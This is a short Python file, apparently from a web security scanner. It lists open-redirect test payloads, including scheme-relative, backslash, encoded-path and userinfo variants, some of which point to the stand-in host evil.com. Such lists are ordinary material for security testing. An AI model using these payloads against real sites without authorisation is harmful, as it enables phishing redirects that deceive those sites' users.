# payloads/redirect.py
"""
Open Redirect payloads: absolute, scheme-relative, path-confusion, userinfo tricks, backslash variants.
"""

redirect_payloads = [
    "https://example.com",
    "//example.com",
    "/\\example.com",
    "///example.com",
    "http:\\\\example.com",
    "https://example.com/%2e%2e",
    "http://example.com@evil.com",
    "///@example.com",
    "http://%2F%2Fevil.com",
]
